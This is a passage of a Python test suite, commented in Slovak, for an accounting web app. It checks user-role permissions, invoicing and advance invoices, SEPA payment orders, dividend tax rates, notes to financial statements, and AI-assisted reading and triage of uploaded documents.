        assert s_own.get(A + "/documents").status_code == 200 and s_own.get(A + "/reports/open-items").status_code == 200
        assert s_own.post(A + "/inbox?filename=blok.pdf", content=b"%PDF-1.4").status_code == 200
        for path in ("/journal", "/reports/trial-balance", "/audit", "/vat/2054-02"):
            assert s_own.get(A + path).status_code == 403, path
        assert s_own.post(A + "/entries", json={"date": "2054-02-01", "md": "501", "d": "211", "amount": 1}).status_code == 403
        assert s_own.patch(A, json={"iban": "SK3112000000198742637541"}).status_code == 403 and s_own.post(A + f"/documents/{inv.json()['id']}/post").status_code == 403
        assert "note" not in s_own.get(A + "/lookups").json()["company"]
        other = admin.post(B + "/partners", json={"name": "Cudzí partner"}).json()["id"]
        assert s_own.post(A + "/invoices", json={"kind": "FV", "partner_id": other, "date_issue": "2054-02-03", "lines": [{"text": "x", "qty": 1, "price": 1}]}).status_code == 400
        # klient - fakturácia: faktúry a doklady áno, saldokonto a platby nie; čitateľ len číta a nevidí audit
        assert s_stf.get(A + "/documents").status_code == 200 and s_stf.get(A + "/reports/open-items").status_code == 403
        assert s_ro.get(A + "/journal").status_code == 200 and s_ro.get(A + "/audit").status_code == 403
        assert s_ro.post(A + "/entries", json={"date": "2054-02-01", "md": "501", "d": "211", "amount": 1}).status_code == 403
        # len na čítanie: výpočty cez POST, ktoré nič nezapisujú, smie (inak by sa mu neotvorila Závierka a daň); uložiť vstupy nie
        before = s_acc.post(A + "/reports/dppo", json={"stored": True}).json()["inputs"]
        r = s_ro.post(A + "/reports/dppo", json={"year": 2054, "manual_add": 777})
        assert r.status_code == 200 and s_acc.post(A + "/reports/dppo", json={"stored": True}).json()["inputs"] == before
        assert s_ro.post(A + "/reports/dppo/record", json={}).status_code == 403 and s_ro.get(A + "/odoo").status_code == 403
        # klient vystaví faktúru: číslo z radu a PDF hneď, riadky čakajú na schválenie; vystavenú už nemení, návrh zmazať smie
        body = {"kind": "FV", "partner": "Odberateľ", "date_issue": "2054-02-10", "date_tax": "2054-02-10", "lines": [{"text": "Služba", "qty": 2, "price": 150}]}
        draft = s_own.post(A + "/invoices", json=body).json()
        assert draft["number"].startswith("NFV") and s_stf.delete(A + f"/invoices/{draft['id']}").status_code == 200
        iss = s_own.post(A + "/invoices", json={**body, "post": True}).json()
        assert iss["number"].startswith("FV2054-") and iss["status"] == "proposed" and iss["meta"]["invoice"]["issued"]["by"] == "Klient Majiteľ" and iss["total"] == 300
        assert s_own.get(A + f"/documents/{iss['id']}/invoice.pdf").content[:4] == b"%PDF"
        assert s_own.put(A + f"/invoices/{iss['id']}", json={**body, "lines": [{"text": "Iné", "qty": 1, "price": 1}]}).status_code == 400
        assert s_own.delete(A + f"/invoices/{iss['id']}").status_code == 400
        full_doc = s_acc.get(A + f"/documents/{iss['id']}").json()
        assert "vystavil klient" in full_doc["ai_note"] and all(e["status"] == "draft" for e in full_doc["entries"])
        # stav úhrady v zozname faktúr: úhrada z banky (aj ešte neschválená) faktúru uhrádza, čiastočná úhrada ukáže zostatok
        st = lambda: {d["id"]: d for d in s_own.get(A + "/documents").json()}
        assert st()[iss["id"]]["pay_state"] in ("open", "overdue") and st()[iss["id"]]["balance"] == 300
        pay1 = s_acc.post(A + "/entries", json={"date": "2054-02-12", "md": "221", "d": "311", "amount": 120, "ref": iss["vs"], "partner_id": iss["partner_id"], "status": "draft"}).json()
        assert st()[iss["id"]]["balance"] == 180 and st()[iss["id"]]["pay_state"] in ("partial", "overdue")
        s_acc.post(A + "/entries", json={"date": "2054-02-13", "md": "221", "d": "311", "amount": 180, "ref": iss["vs"], "partner_id": iss["partner_id"]})
        assert st()[iss["id"]]["pay_state"] == "paid"
        for e in (x for x in s_acc.get(A + "/journal").json() if x["d"] == "311" and x["ref"] == iss["vs"]):      # úhrady preč, nech sedia čísla nižšie
            assert s_acc.delete(A + f"/entries/{e['id']}").status_code == 200
        # opravná faktúra k vystavenej faktúre: klient ju vystaví, páruje sa s pôvodnou; k návrhu ani k cudzej faktúre nie
        cr = s_own.post(A + "/invoices", json={**body, "corrects": iss["id"], "post": True, "lines": [{"text": "Zľava", "qty": -1, "price": 50}]})
        assert cr.status_code == 200 and cr.json()["meta"]["invoice"]["type"] == "credit" and cr.json()["meta"]["invoice"]["corrects"]["id"] == iss["id"] and cr.json()["total"] == -50
        assert st()[iss["id"]]["balance"] == 250 and "pay_state" not in st()[cr.json()["id"]]
        dr = s_own.post(A + "/invoices", json=body).json()
        assert s_own.post(A + "/invoices", json={**body, "corrects": dr["id"]}).status_code == 400 and s_own.post(A + "/invoices", json={**body, "corrects": 999999}).status_code == 400
        assert s_own.delete(A + f"/invoices/{dr['id']}").status_code == 200
        # zálohová faktúra: klient ju vystaví, po schválenej platbe ju vyúčtuje faktúrou s odpočítaným preddavkom
        zv = s_own.post(A + "/invoices", json={**body, "kind": "ZV", "post": True, "lines": [{"text": "Záloha", "qty": 1, "price": 200}]}).json()
        assert zv["status"] == "posted" and zv["number"].startswith("ZV2054-") and st()[zv["id"]]["pay_state"] in ("open", "overdue")
        wait = s_acc.post(A + "/entries", json={"date": "2054-02-14", "md": "221", "d": "324", "amount": 200, "ref": zv["vs"], "partner_id": zv["partner_id"], "status": "draft"}).json()
        fin = {**body, "advance_of": zv["id"], "post": True, "lines": [{"text": "Dodávka", "qty": 1, "price": 500}]}
        assert s_own.post(A + "/invoices", json=fin).status_code == 400                    # platba ešte nie je schválená
        assert s_acc.delete(A + f"/entries/{wait['id']}").status_code == 200
        s_acc.post(A + "/entries", json={"date": "2054-02-14", "md": "221", "d": "324", "amount": 200, "ref": zv["vs"], "partner_id": zv["partner_id"]})
        assert st()[zv["id"]]["pay_state"] == "paid" and st()[zv["id"]]["paid"] == 200
        fv = s_own.post(A + "/invoices", json=fin).json()
        assert fv["meta"]["invoice"]["type"] == "final" and fv["meta"]["invoice"]["to_pay"] == 300 and fv["total"] == 500
        assert st()[zv["id"]]["settled_by"] == fv["ext_number"] and st()[fv["id"]]["balance"] == 300
        assert s_own.post(A + "/invoices", json=fin).status_code == 400                    # zálohová faktúra je už vyúčtovaná
        # prehľad: s návrhmi pohľadávky 300 + 100 z prvej faktúry + 5 z návrhu interného dokladu, len schválené 0; záväzok 10 zo zaúčtovanej FP je v oboch
        both, posted = s_own.get(A + "/client/summary").json(), s_own.get(A + "/client/summary?posted_only=1").json()
        assert both["receivables"]["total"] == 655 and posted["receivables"]["total"] == 0 and both["revenue"] == 850 and posted["revenue"] == 0
        assert both["payables"]["total"] == posted["payables"]["total"] == 10 and both["waiting"]["proposed"] >= 2 and both["vat"] is None
        assert s_stf.get(A + "/client/summary").status_code == 403
        # úhrady: schválený záväzok a k nemu neschválená prijatá faktúra (označená); príkaz SEPA berie sumy zo servera
        up = admin.post(A + "/documents", json={"kind": "FP", "partner": "Dodávateľ", "ext_number": "N77", "vs": "7700077", "date_issue": "2054-02-11", "date_due": "2054-02-25",
                                                "total": 55.5, "post": False, "lines": [{"account": "518", "base": 55.5}]}).json()
        admin.patch(A + f"/partners/{up['partner_id']}", json={"iban": "SK3112000000198742637541"})
        admin.patch(A, json={"iban": "SK6807200002891987426353"})
        pm = s_own.get(A + "/client/payments").json()
        ap, un = [x for x in pm["payables"] if x["approved"]], [x for x in pm["payables"] if not x["approved"]]
        new = next(x for x in un if x["amount"] == 55.5)
        assert [x["amount"] for x in ap] == [10] and new["iban_checked"] and new["vs"] == "7700077"
        # vystavená faktúra čaká na schválenie; návrh faktúry, ktorý ešte nebol vystavený, pohľadávkou nie je
        assert any(x["amount"] == 250 and not x["approved"] for x in pm["receivables"])       # 300 mínus opravná faktúra 50
        nd = s_own.post(A + "/invoices", json={**body, "lines": [{"text": "Návrh", "qty": 1, "price": 999}]}).json()
        assert all(x["amount"] != 999 for x in s_own.get(A + "/client/payments").json()["receivables"]) and s_own.get(A + "/client/summary").json()["revenue"] == 850
        assert s_own.delete(A + f"/invoices/{nd['id']}").status_code == 200
        # doklad v schránke bez návrhu sa dá uhradiť podľa sumy z hlavičky
        box = s_own.post(A + "/inbox?filename=fa.pdf", content=b"%PDF-1.4").json()["id"]
        admin.patch(A + f"/documents/{box}", json={"partner_id": up["partner_id"], "total": 20, "vs": "2000020", "date_due": "2054-03-01"})
        assert any(x["key"] == f"d|{box}" and x["amount"] == 20 and not x["approved"] for x in s_own.get(A + "/client/payments").json()["payables"])
        x = s_own.post(A + "/client/sepa", json={"keys": [ap[0]["key"], new["key"], "d|999999"], "date": "2054-02-20"})
        assert x.status_code == 200 and x.text.count("<CdtTrfTxInf>") == 2 and "<InstdAmt Ccy=\"EUR\">55.50</InstdAmt>" in x.text and "7700077" in x.text
        assert s_own.post(A + "/client/sepa", json={"keys": []}).status_code == 400 and s_stf.get(A + "/client/payments").status_code == 403
        # príkaz na úhradu dane (napr. zrážková daň) si klient - majiteľ vyrobí sám
        assert s_own.get(A + "/tax-payment?tax=zrazka&kind=1700&period=M&value=1&year=2054&basis=tax&amount=19").status_code in (200, 400)
        assert s_stf.get(A + "/tax-payment?tax=zrazka&amount=19").status_code == 403
        # dividendy: majiteľ počíta a pošle len návrh (aj keď žiada zaúčtovanie), fakturant nič, junior návrh, účtovníčka účtuje
        div = {"profit_year": 2025, "decided": "2054-01-05", "paid": "2054-01-08", "post": True, "recipients": [{"name": "Klient Majiteľ", "kind": "fo", "amount": 1000}]}
        assert s_own.post(A + "/dividends/calc", json=div).json()["tax"] == 70 and s_own.get(A + "/dividends/info").status_code == 200
        assert s_own.post(A + "/dividends", json=div).json()["status"] == "proposed" and "druhýkrát sa nezapíše" in s_jun.post(A + "/dividends", json=div).json()["detail"] and s_jun.post(A + "/dividends", json={**div, "force": True}).json()["status"] == "proposed"
        assert s_stf.post(A + "/dividends/calc", json=div).status_code == 403 and s_ro.post(A + "/dividends", json=div).status_code == 403
        assert s_acc.post(A + "/dividends", json={**div, "force": True}).json()["status"] == "posted"
        # čítanie dokladov modelom: stroj mení len správca, klient k nemu nemá prístup, čítanie spúšťa účtovník alebo junior
        assert s_acc.put("/api/v1/ai", json={"engine": "off"}).status_code == 403 and admin.put("/api/v1/ai", json={"engine": "off"}).json()["engine"] == "off"
        assert s_own.get(A + "/ai").status_code == 403 and s_stf.get("/api/v1/ai").status_code == 403 and s_acc.get(A + "/ai").json()["ai_read"] is False
        up = s_own.post(A + "/inbox?filename=blok.png&kind=FP", content=b"\x89PNG\r\n\x1a\n" + b"0" * 64).json()
        assert s_own.post(A + f"/documents/{up['id']}/read?wait=1").status_code == 403 and s_stf.post(A + "/ai/read-inbox").status_code == 403
        assert s_jun.post(A + f"/documents/{up['id']}/read?wait=1").json()["documents"] == [] and s_jun.patch(A, json={"ai_read": 1}).status_code == 403
        # poznámky: číta každý, kto vidí účtovníctvo; ukladá len účtovník
        assert s_ro.get(A + "/notes").status_code == 200 and s_own.get(A + "/notes").status_code == 403
        assert s_jun.put(A + "/notes", json={"year": 2054, "answers": {"employees": 1}}).status_code == 403
        assert s_acc.put(A + "/notes", json={"year": 2054, "answers": {"employees": 1}}).json()["missing"] == []
        # prístup s dátumom konca, vypnutý používateľ, zmena hesla odhlási, posledný správca sa nedá zrušiť
        admin.put(f"/api/v1/users/{ro}/companies/{a_id}", json={"role": "readonly", "until": "2020-01-01"})
        assert s_ro.get(A + "/journal").status_code == 403
        admin.patch(f"/api/v1/users/{stf}", json={"active": False})
        assert s_stf.get(A + "/documents").status_code == 401
        seen = s_own.get("/api/v1/overview").json()
        assert [r["id"] for r in seen] == [a_id] and seen[0]["role"] == "owner" and seen[0]["waiting"] >= 1 and "bank_rows" not in seen[0] and "locked_until" not in seen[0]
        admin.patch(f"/api/v1/users/{own}", json={"password": "nove-heslo-456"})
        assert s_own.get(A + "/documents").status_code == 401
        assert admin.patch(f"/api/v1/users/{boss['id']}", json={"admin": False}).status_code == 400
        assert admin.delete(f"/api/v1/users/{boss['id']}").status_code == 400
        # kľúč stroja patrí jednej firme a zakladá ho len správca
        assert admin.post("/api/v1/api-keys", json={"name": "bez firmy", "role": "full"}).status_code == 400
        key = admin.post("/api/v1/api-keys", json={"name": "príjem", "role": "draft", "company_id": a_id}).json()["key"]
        assert [c["id"] for c in C.get("/api/v1/companies", headers={"x-api-key": key}).json()] == [a_id]
        assert C.get(B + "/journal", headers={"x-api-key": key}).status_code == 403
        # Moje firmy: správca všetky firmy, účtovníčka len svoju s číslami, klient len názov, rolu a počet čakajúcich dokladov
        ov = {r["id"]: r for r in admin.get("/api/v1/overview").json()}
        assert {a_id, b_id} <= set(ov) and ov[a_id]["waiting"] >= 1 and ov[a_id]["last_posted"] == "2054-02-14" and ov[a_id]["vat"] is None and ov[a_id]["year_closed"] is False
        mine = s_acc.get("/api/v1/overview").json()
        assert [r["id"] for r in mine] == [a_id] and mine[0]["role"] == "accountant" and "bank_rows" in mine[0]
        assert C.get("/docs").status_code == 401 and admin.get("/docs").status_code == 200
        tries = [client().post("/api/v1/login", json={"login": "banka", "password": "hadam-" + str(i)}).status_code for i in range(9)]
        assert tries[:8] == [401] * 8 and tries[8] == 429                      # hádanie hesla sa po ôsmich pokusoch zastaví
        assert client().post("/api/v1/login", json={"login": "banka", "password": "heslo-banka-123"}).status_code == 429
        log = admin.get(A + "/audit?limit=200").json()
        assert any(r["obj"] == "company" and "client_books" in (r["detail"] or "") for r in log)       # zmeny nastavení firmy sú v audit logu
        assert s_acc.post("/api/v1/logout").status_code == 200 and s_acc.get(A + "/journal").status_code == 401
    finally:                    # späť do režimu jedného používateľa, aby ostatné testy bežali ako doteraz
        for t in ("sessions", "user_company", "users"):
            db.run(f"DELETE FROM {t}")
        db.commit()
    assert C.get("/api/v1/me").json()["mode"] == "single" and C.get(A + "/journal").status_code == 200


def test_dividends_rates_payment_and_entries():
    """Oddiel F: podiely na zisku - sadzba podľa roka zisku a druhu príjemcu (§ 43 ods. 1, § 52 ods. 24, § 52zi, § 52zzz, § 52zzzb ZDP),
    zaokrúhlenie dane (§ 47), príkaz na úhradu dane do 15. dňa nasledujúceho mesiaca (§ 43 ods. 11) a interný doklad 428 / 364, 364 / 342."""
    one = lambda year, kind="fo", amount=1000.55, **kw: C.post(U + "/dividends/calc", json={"profit_year": year, "decided": "2026-06-30", "paid": "2026-06-30",
                                                                                   "recipients": [{"name": "A", "kind": kind, "amount": amount, **kw}]}).json()
    assert [(one(y)["rows"][0]["rate"], one(y)["rows"][0]["tax"]) for y in (2025, 2024, 2023, 2017, 2016, 2004, 2003)] == \
        [(7, 70.04), (10, 100.06), (7, 70.04), (7, 70.04), (0, 0), (0, 0), (7, 70.04)]
    assert one(2025, "po")["tax"] == 0 and one(2025, "ns")["rows"][0]["tax"] == 350.19 and one(2025, rate="15")["rows"][0]["tax"] == 150.08
    assert any("zdravotn" in w for w in one(2016)["warnings"]) and not one(2010)["warnings"] and one(2016)["payment"] is None
    info = C.get(U + "/dividends/info?date=2026-06-30").json()
    assert info["available"]["a428"] == 15100 and info["available"]["total"] == 15100 and info["available"]["unclosed_year"] is None
    body = {"profit_year": 2025, "decided": "2026-06-30", "paid": "2026-07-10", "post": True,
            "recipients": [{"name": "Ján Spoločník", "kind": "fo", "amount": "10 000"}, {"name": "Holding s. r. o.", "kind": "po", "amount": 5000}]}
    c = C.post(U + "/dividends/calc", json=body).json()
    assert (c["total"], c["tax"], c["net"], c["source_account"], c["warnings"]) == (15000, 700, 14300, "428", [])
    assert c["payment"]["vs"] == "1700072026" and c["payment"]["splatnost"] == "2026-08-17" and c["payment"]["suma"] == 700      # 15. 8. 2026 je sobota
    assert C.get(U + "/tax-payment.pdf", params=c["payment_query"]).content[:4] == b"%PDF"
    # viac, ako je na účtoch, a pokles vlastného imania pod základné imanie: upozornenia, nie zákaz
    w = C.post(U + "/dividends/calc", json={**body, "recipients": [{"name": "Ján Spoločník", "kind": "fo", "amount": 16000}]}).json()["warnings"]
    assert len(w) == 2 and "428, 429 a 431" in w[0] and "§ 179 ods. 4" in w[1]
    for bad in ({**body, "paid": "2026-06-01"}, {**body, "profit_year": 2026}, {**body, "recipients": []}, {**body, "recipients": [{"name": "X", "kind": "fo", "amount": -5}]},
                {**body, "recipients": [{"name": "X", "kind": "sro", "amount": 5}]}, {**body, "decided": "2031-06-30", "paid": "2031-06-30"}):
        assert C.post(U + "/dividends", json=bad).status_code == 400, bad
    r = C.post(U + "/dividends", json=body).json()
    assert r["status"] == "posted" and r["number"].startswith("ID")
    d = C.get(U + f"/documents/{r['id']}").json()
    assert sorted((e["date"], e["md"], e["d"], e["amount"], e["partner"]) for e in d["entries"]) == [
        ("2026-06-30", "428", "364", 5000, "Holding s. r. o."), ("2026-06-30", "428", "364", 10000, "Ján Spoločník"), ("2026-07-10", "364", "342", 700, "Ján Spoločník")]
    assert C.get(U + "/dividends/info?date=2026-07-31").json()["available"]["a428"] == 100
    draft = C.post(U + "/dividends", json={**body, "post": False, "recipients": [{"name": "Ján Spoločník", "kind": "fo", "amount": 50}]}).json()
    assert draft["status"] == "proposed"
    tb = C.get(U + "/reports/trial-balance").json()["check"]
    assert abs(tb["sum_md"] - tb["sum_d"]) < 0.01


def test_notes_to_financial_statements_micro_and_small():
    """Oddiel F: krátke poznámky podľa prílohy č. 1 opatrení MF/15464/2013-74 (mikro) a MF/23378/2014-74 (malá ÚJ): uvádzajú sa len body
    s obsahovou náplňou; počet zamestnancov sa dopĺňa ručne a bez neho PDF nevznikne; texty sa do ďalšieho roka prenesú."""
    from app import notes
    C.put(U + "/notes", json={"year": 2026, "answers": {"employees": "", "group": ""}})
    n = C.get(U + "/notes").json()
    assert n["form"] == "MUJ" and n["label"] == "Poznámky Úč MÚJ 3 - 01" and n["missing"] == ["priemerný prepočítaný počet zamestnancov"]
    assert [s["art"] for s in n["sections"]] == ["Čl. I", "Čl. II", "Čl. III"] or [s["art"] for s in n["sections"]] == ["Čl. I", "Čl. II"]
    art = lambda b, a: {i["no"]: i["text"] for s in b["sections"] if s["art"] == a for i in s["items"]}
    assert art(n, "Čl. I")["(1)"].startswith("DEMO Ateliér s. r. o., ") and "(3)" not in art(n, "Čl. I") and "nepretržite pokračovať" in art(n, "Čl. II")["(1)"]
    assert "(4)" not in art(n, "Čl. III")                                      # kapitálový fond z príspevkov firma nemá - bod sa neuvádza
    assert C.get(U + "/export/notes.pdf").status_code == 400
    assert C.put(U + "/notes", json={"year": 2026, "answers": {"employees": -1}}).status_code == 400
    n = C.put(U + "/notes", json={"year": 2026, "answers": {"employees": "3,5", "going_concern": False, "organs": "Konateľovi bola poskytnutá pôžička 1 000 EUR."}}).json()
    assert n["missing"] == ["dôvod pri nesplnenom predpoklade pokračovania v činnosti"]
    n = C.put(U + "/notes", json={"year": 2026, "answers": {"employees": "3,5", "going_concern": True, "organs": "Konateľovi bola poskytnutá pôžička 1 000 EUR."}}).json()
    assert n["missing"] == [] and art(n, "Čl. I")["(3)"] == "Priemerný prepočítaný počet zamestnancov: 3,5" and art(n, "Čl. III")["(5)"].startswith("Konateľovi")
    pdf = C.get(U + "/export/notes.pdf")
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF"
    import pypdfium2
    doc = pypdfium2.PdfDocument(pdf.content)
    text = doc[0].get_textpage().get_text_range()
    assert len(doc) == 1 and "Poznámky Úč MÚJ 3 - 01" in text and "DIČ" in text and "3,5" in text
    # malá účtovná jednotka: ďalšie povinné údaje a členenie na sedem článkov
    p = C.get(U + "/notes?form=POD").json()
    assert p["label"] == "Poznámky Úč PODV 3 - 01" and p["missing"] == ["opis vykonávanej činnosti"] and {f["key"] for f in p["fields"]} >= {"activity", "prev_approved", "events"}
    p = C.put(U + "/notes", json={"year": 2026, "form": "POD", "answers": {"activity": "Architektonické činnosti.", "prev_approved": "2026-05-20", "events": "Bez významných udalostí."}}).json()
    assert p["missing"] == [] and "20. 5. 2026" in art(p, "Čl. I")["(2)"] and art(p, "Čl. I")["(5)"].endswith("3,5") and art(p, "Čl. VI")[""] == "Bez významných udalostí."
    assert C.get(U + "/export/notes.pdf?form=POD").content[:4] == b"%PDF"
    # ďalší rok: texty sa prenesú, počet zamestnancov sa pýta znova a minuloročný sa ponúkne ako porovnanie
    a27 = notes.answers(CID, 2027)
    assert a27["organs"].startswith("Konateľovi") and a27.get("employees") in (None, "") and str(a27["employees_prev"]).replace(".", ",") == "3,5"


def test_reading_documents_triage_archives_and_pdf_statement(tmp_path):
    """Vrstva čítania dokladov: bez modelu číta program len text PDF; model sa zapína pre celý program (stroj) a pri firme (súhlas).
    Program z prečítaných údajov rozhodne, čí je doklad a či sa účtuje; nič sa nezaúčtuje samo. Odpovede modelu sú tu prehrávané
    záznamy (stroj replay) k vymysleným dokladom z tools/ai_samples.py."""
    import importlib.util
    from app import db, engine, intake, reader
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(smp)
    expect = smp.build(tmp_path)
    blob = lambda n: (tmp_path / n).read_bytes()
    up = lambda n, data=None: C.post(U + f"/inbox?filename={n}&kind=FP", content=data if data is not None else blob(n)).json()
    read = lambda d, q="": C.post(U + f"/documents/{d['id']}/read?wait=1{q}").json()
    doc = lambda i: C.get(U + f"/documents/{i}").json()
    try:
        # 1. bez modelu: PDF s textom prečíta program (opatrne, s upozornením), fotku nie; nič sa neodosiela
        assert C.get("/api/v1/ai").json()["engine"] == "off" and C.get(U + "/ai").json()["ai_read"] is False
        r = read(up("faktura_operator_2026-12b.pdf"))
        d = doc(r["documents"][0]["id"])
        assert r["documents"][0]["decision"] == "book" and d["status"] == "proposed" and d["partner"] == "Vzorový operátor, a. s." and d["total"] == 98.4
        assert d["ext_number"] == "8813202612" and d["date_issue"] == "2026-12-10" and d["ai_note"].startswith("[program (text PDF)]") and d["meta"]["read"]["decision"] == "book"
        assert {(e["md"], e["d"]) for e in d["entries"]} == {("518", "321"), ("343", "321")} and all(e["status"] == "draft" for e in d["entries"])
        C.delete(U + f"/documents/{d['id']}")
        png = up("blok_phm.png")
        assert read(png)["documents"] == [] and doc(png["id"])["status"] == "inbox"
        z = read(up("zmluva_o_dielo.pdf"))["documents"][0]
        assert z["decision"] == "skip" and doc(z["id"])["status"] == "inbox" and "Zmluva" in doc(z["id"])["ai_note"] and not doc(z["id"])["entries"]
        o = read(up("faktura_ina_firma.pdf"))["documents"][0]
        assert o["decision"] == "skip" and "99000077" in doc(o["id"])["ai_note"] and doc(o["id"])["partner"] is None
        v = read(up("vypis_2026-12.pdf"))["documents"][0]
        assert v["decision"] == "ask" and "camt.053" in doc(v["id"])["ai_note"]
        for i in (z["id"], o["id"], v["id"]):
            C.delete(U + f"/documents/{i}")
        assert C.get(U + "/ai").json()["rows"] == []
        # 2. stroj je pripravený, ale firma čítanie modelom nepovolila: stále číta len program
        st = C.put("/api/v1/ai", json={"engine": "replay", "replay": str(tmp_path / "zaznamy")}).json()
        assert st["ready"] and not st["leaves"] and "key" not in st and C.put("/api/v1/ai", json={"engine": "gpt"}).status_code == 400
        h = read(up("faktura_hotel.pdf"))["documents"][0]
        assert h["decision"] == "ask" and doc(h["id"])["ai_note"].startswith("[program (text PDF)]") and C.get(U + "/ai").json()["rows"] == []
        C.delete(U + f"/documents/{h['id']}")
        # 3. firma povolila: model číta, program triedi
        assert C.patch(U, json={"ai_read": 1}).status_code == 200
        b = read(png)["documents"][0]
        bd = doc(b["id"])
        assert b["decision"] == "book" and bd["partner"] == "Čerpacia stanica Vzor, s. r. o." and bd["total"] == 49.2 and bd["meta"]["simplified"] is True
        assert {e["vat_code"] for e in bd["entries"]} == {"N23B"} and "blok bez odberateľa" in bd["ai_note"] and bd["ai_conf"] < 0.8
        f = read(up("faktura_papiernictvo.pdf"))["documents"][0]
        fd = doc(f["id"])
        assert f["decision"] == "book" and fd["partner"] == "Papiernictvo Vzor, s. r. o." and fd["vs"] == "20260471" and fd["date_due"] == "2026-12-22" and fd["total"] == 177.74
        assert sorted(e["amount"] for e in fd["entries"]) == [14.84, 18.4, 64.5, 80.0] and {e["md"] for e in fd["entries"]} == {"501", "343"}
        again = up("faktura_papiernictvo.pdf")                                  # ten istý súbor druhýkrát: odmietne sa už pri nahratí
        assert "druhýkrát sa nenahráva" in again.get("detail", "") and fd["number"] in again["detail"]
        s = read(up("sken_bloky.pdf"))["documents"]                             # dva bloky na dvoch stranách: dva doklady, druhý len so svojou stranou
        s2 = doc(s[1]["id"])
        assert [x["decision"] for x in s] == ["book", "book"] and s2["file_name"] == "sken_bloky_s2.pdf" and s2["total"] == 13.0 and [(e["md"], e["amount"], e["vat_code"]) for e in s2["entries"]] == [("513", 13.0, "N0")]      # pohostenie: pravidlo kancelárie, celá suma bez odpočtu
        from pypdf import PdfReader
        assert len(PdfReader(db.one("SELECT file_path FROM documents WHERE id=?", (s2["id"],))["file_path"]).pages) == 1
        z = read(up("zmluva_o_dielo.pdf"))["documents"][0]
        assert z["decision"] == "skip" and "Ján Príklad" in doc(z["id"])["ai_note"]
        h = read(up("faktura_hotel.pdf"))["documents"][0]                       # hotel na meno fyzickej osoby: otázka, nie faktúra firmy
        hd = doc(h["id"])
        assert h["decision"] == "ask" and hd["status"] == "inbox" and "cestovných náhrad" in hd["ai_note"] and "Ing. Peter Demo" in hd["ai_note"] and not hd["entries"] and hd["partner"] is None
        o = read(up("faktura_ina_firma.pdf"))["documents"][0]
        assert o["decision"] == "skip" and "Iná Firma, s. r. o. (IČO 99000077)" in doc(o["id"])["ai_note"]
        p = read(up("zalohova_faktura_skolenie.pdf"))["documents"][0]
        assert p["decision"] == "ask" and "preddavok" in doc(p["id"])["ai_note"]
        # zálohová faktúra zo schránky: prečítané údaje stačia na zaevidovanie, príloha prejde na ZP a doklad zo schránky zanikne
        pr = doc(p["id"])["meta"]["read"]
        assert (pr["number"], pr["vs"], pr["date_due"]) == ("ZF260090", "260090", "2026-12-18") and pr["lines"] and all(set(l) == {"base", "rate"} for l in pr["lines"])
        zp_body = {"kind": "ZP", "from_doc": p["id"], "partner": {k: v for k, v in pr["supplier"].items() if k != "person"}, "ext_number": pr["vs"], "vs": pr["vs"],
                   "date_issue": "2026-12-11", "date_due": pr["date_due"], "lines": [{"account": "314", "base": l["base"], "vat_code": f"N{l['rate']:g}" if l["rate"] else ""} for l in pr["lines"]]}
        assert C.post(U + "/documents", json={**zp_body, "from_doc": b["id"]}).status_code == 400          # blok má návrh: nie je to doklad zo schránky
        zp = C.post(U + "/documents", json=zp_body).json()
        assert zp["kind"] == "ZP" and zp["status"] == "posted" and zp["file_name"] == "zalohova_faktura_skolenie.pdf" and not zp["entries"] and zp["vs"] == "260090"
        assert zp["total"] == round(sum(l["base"] * (1 + l["rate"] / 100) for l in pr["lines"]), 2) and zp["partner"] and "preddavok" in zp["ai_note"]
        assert C.get(U + f"/documents/{p['id']}").status_code == 404 and C.get(U + f"/documents/{zp['id']}/file").status_code == 200
        assert db.one("SELECT COUNT(*) n FROM documents WHERE file_name='zalohova_faktura_skolenie.pdf'")["n"] == 1
        # vybaviť bez účtovania: zmluva ostáva v evidencii s prílohou a dôvodom, nie medzi dokladmi na spracovanie; dá sa vrátiť
        assert C.post(U + f"/documents/{z['id']}/settle", json={"reason": ""}).status_code == 400
        sz = C.post(U + f"/documents/{z['id']}/settle", json={"reason": "Zmluva cudzích strán, firmy sa netýka"}).json()
        assert sz["status"] == "settled" and sz["meta"]["settled"]["reason"].startswith("Zmluva") and sz["file_name"] == "zmluva_o_dielo.pdf"
        assert z["id"] not in {x["id"] for x in C.get(U + "/documents?status=inbox,proposed").json()}
        assert [x["settled"] for x in C.get(U + "/documents?status=settled").json() if x["id"] == z["id"]] == ["Zmluva cudzích strán, firmy sa netýka"]
        assert C.post(U + f"/documents/{z['id']}/propose").status_code == 400 and C.post(U + f"/documents/{z['id']}/read?wait=1").status_code == 400
        assert C.post(U + f"/documents/{z['id']}/unsettle").json()["status"] == "inbox" and "settled" not in doc(z["id"])["meta"]
        # zmazanie dokladu zmaže aj jeho súbor; súbor, ktorý nesie iný doklad, ostáva
        import os as _os
        fpath = db.one("SELECT file_path FROM documents WHERE id=?", (o["id"],))["file_path"]
        assert _os.path.isfile(fpath) and C.delete(U + f"/documents/{o['id']}").status_code == 200 and not _os.path.exists(fpath)
        twin = up("faktura_ina_firma.pdf")
        tpath = db.one("SELECT file_path FROM documents WHERE id=?", (twin["id"],))["file_path"]
        db.run("UPDATE documents SET file_path=? WHERE id=?", (tpath, h["id"])); db.commit()
        assert C.delete(U + f"/documents/{twin['id']}").status_code == 200 and _os.path.isfile(tpath)
        # faktúra s riadkom na 321 bez partnera sa neschváli (ani hromadne), kým partner nie je doplnený
        np_ = C.post(U + "/documents", json={"kind": "FP", "ext_number": "BEZP-1", "date_issue": "2026-12-10", "lines": [{"account": "518", "base": 50, "vat_code": ""}]}).json()
        bad_post = C.post(U + f"/documents/{np_['id']}/post")
        assert bad_post.status_code == 400 and "321 bez partnera" in bad_post.json()["detail"]
        bulk = C.post(U + "/documents-bulk/post", json={"ids": [np_["id"]]}).json()
        assert bulk["posted"] == [] and "bez partnera" in bulk["skipped"][0]["reason"]
        assert C.patch(U + f"/documents/{np_['id']}", json={"partner": "Nový dodávateľ bez histórie, s. r. o."}).status_code == 200
        assert C.post(U + f"/documents/{np_['id']}/post").status_code == 200 and db.one("SELECT 1 FROM partners WHERE name='Nový dodávateľ bez histórie, s. r. o.'")
        # mesačná mzdová rekapitulácia: mzdový doklad ako návrh, kontrola zložiek proti sume na výplatu, druhý raz za ten istý mesiac nie
        mz = read(up("mzdy_rekapitulacia_2026-11.pdf"))["documents"][0]
        md_ = doc(mz["id"])
